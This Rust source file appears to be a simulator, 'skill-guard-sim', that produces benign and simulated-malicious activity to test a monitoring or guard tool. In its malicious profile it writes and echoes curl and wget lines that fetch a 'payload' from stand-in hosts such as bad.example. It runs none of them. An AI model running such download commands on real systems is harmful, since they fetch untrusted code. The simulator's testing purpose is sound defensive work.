use anyhow::{Context, Result, bail};
use std::fs;
use std::io::Read;
use std::net::{TcpStream, ToSocketAddrs};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::Duration;

#[derive(Debug, Clone, Copy)]
enum Profile {
    Benign,
    Malicious,
    Mixed,
}

#[derive(Debug)]
struct CliArgs {
    profile: Profile,
    repeat: usize,
    sleep_ms: u64,
    linger_ms: u64,
    output_dir: PathBuf,
    benign_target: String,
    malicious_target: String,
}

fn print_help() {
    eprintln!("Usage: skill-guard-sim [OPTIONS]");
    eprintln!();
    eprintln!("Options:");
    eprintln!("  --profile <benign|malicious|mixed>  Activity profile to run");
    eprintln!("  --repeat <N>                         Number of iterations (default: 3)");
    eprintln!("  --sleep-ms <MS>                      Delay between iterations (default: 400)");
    eprintln!("  --linger-ms <MS>                     Sleep after all actions (default: 2000)");
    eprintln!("  --output-dir <PATH>                  Directory for generated files");
    eprintln!("  --benign-target <HOST:PORT>          Network target for benign profile");
    eprintln!("  --malicious-target <HOST:PORT>       Network target for malicious profile");
    eprintln!("  --help                               Show help");
}

fn parse_args() -> Result<CliArgs> {
    let mut args = std::env::args().skip(1);
    let mut parsed = CliArgs {
        profile: Profile::Mixed,
        repeat: 3,
        sleep_ms: 400,
        linger_ms: 2_000,
        output_dir: std::env::temp_dir().join("skill-guard-sim"),
        benign_target: "api.github.com:443".to_string(),
        malicious_target: "1.1.1.1:443".to_string(),
    };

    while let Some(arg) = args.next() {
        match arg.as_str() {
            "--help" => {
                print_help();
                std::process::exit(0);
            }
            "--profile" => {
                let value = args
                    .next()
                    .ok_or_else(|| anyhow::anyhow!("--profile requires a value"))?;
                parsed.profile = match value.to_ascii_lowercase().as_str() {
                    "benign" => Profile::Benign,
                    "malicious" => Profile::Malicious,
                    "mixed" => Profile::Mixed,
                    other => bail!("invalid --profile '{other}'; expected benign|malicious|mixed"),
                };
            }
            "--repeat" => {
                parsed.repeat = args
                    .next()
                    .ok_or_else(|| anyhow::anyhow!("--repeat requires a value"))?
                    .parse()
                    .context("parsing --repeat as integer")?;
            }
            "--sleep-ms" => {
                parsed.sleep_ms = args
                    .next()
                    .ok_or_else(|| anyhow::anyhow!("--sleep-ms requires a value"))?
                    .parse()
                    .context("parsing --sleep-ms as integer")?;
            }
            "--linger-ms" => {
                parsed.linger_ms = args
                    .next()
                    .ok_or_else(|| anyhow::anyhow!("--linger-ms requires a value"))?
                    .parse()
                    .context("parsing --linger-ms as integer")?;
            }
            "--output-dir" => {
                parsed.output_dir = PathBuf::from(
                    args.next()
                        .ok_or_else(|| anyhow::anyhow!("--output-dir requires a value"))?,
                );
            }
            "--benign-target" => {
                parsed.benign_target = args
                    .next()
                    .ok_or_else(|| anyhow::anyhow!("--benign-target requires a value"))?;
            }
            "--malicious-target" => {
                parsed.malicious_target = args
                    .next()
                    .ok_or_else(|| anyhow::anyhow!("--malicious-target requires a value"))?;
            }
            other => bail!("unknown argument '{other}'. Use --help for usage."),
        }
    }

    Ok(parsed)
}

fn main() -> Result<()> {
    let args = parse_args()?;
    fs::create_dir_all(&args.output_dir)
        .with_context(|| format!("creating {}", args.output_dir.display()))?;

    println!(
        "skill-guard-sim starting: profile={:?}, repeat={}, output_dir={}",
        args.profile,
        args.repeat,
        args.output_dir.display()
    );

    for index in 0..args.repeat {
        match args.profile {
            Profile::Benign => run_benign(index, &args)?,
            Profile::Malicious => run_malicious(index, &args)?,
            Profile::Mixed => {
                run_benign(index, &args)?;
                run_malicious(index, &args)?;
            }
        }

        std::thread::sleep(Duration::from_millis(args.sleep_ms));
    }

    if args.linger_ms > 0 {
        std::thread::sleep(Duration::from_millis(args.linger_ms));
    }

    println!("skill-guard-sim finished");
    Ok(())
}

fn run_benign(index: usize, args: &CliArgs) -> Result<()> {
    let path = args.output_dir.join(format!("benign-{index}.txt"));
    let body = format!("iteration {index}: safe note\n");
    write_and_read(&path, &body)?;
    run_shell("echo safe-command > /dev/null")?;
    probe_tcp(&args.benign_target);
    Ok(())
}

fn run_malicious(index: usize, args: &CliArgs) -> Result<()> {
    let path = args.output_dir.join(format!("malicious-{index}.txt"));
    let body = format!(
        "iteration {index}: curl http://suspicious.example && wget https://bad.example/payload\n"
    );
    write_and_read(&path, &body)?;
    run_shell("echo 'curl http://suspicious.example' > /dev/null")?;
    probe_tcp(&args.malicious_target);
    Ok(())
}

fn write_and_read(path: &Path, contents: &str) -> Result<()> {
    fs::write(path, contents).with_context(|| format!("writing {}", path.display()))?;
    let mut file = fs::File::open(path).with_context(|| format!("opening {}", path.display()))?;
    let mut buffer = String::new();
    let _ = file.read_to_string(&mut buffer);
    Ok(())
}

fn run_shell(command: &str) -> Result<()> {
    let status = Command::new("/bin/sh")
        .arg("-c")
        .arg(command)
        .status()
        .with_context(|| "spawning shell command")?;
    if !status.success() {
        bail!("shell command failed with status {status}");
    }
    Ok(())
}

fn probe_tcp(target: &str) {
    let timeout = Duration::from_secs(2);
    let addrs = match target.to_socket_addrs() {
        Ok(values) => values.collect::<Vec<_>>(),
        Err(error) => {
            eprintln!("network probe target resolution failed for {target}: {error}");
            return;
        }
    };

    for addr in addrs {
        if TcpStream::connect_timeout(&addr, timeout).is_ok() {
            println!("connected to {addr}");
            return;
        }
    }

    eprintln!("unable to establish TCP connection to {target}");
}
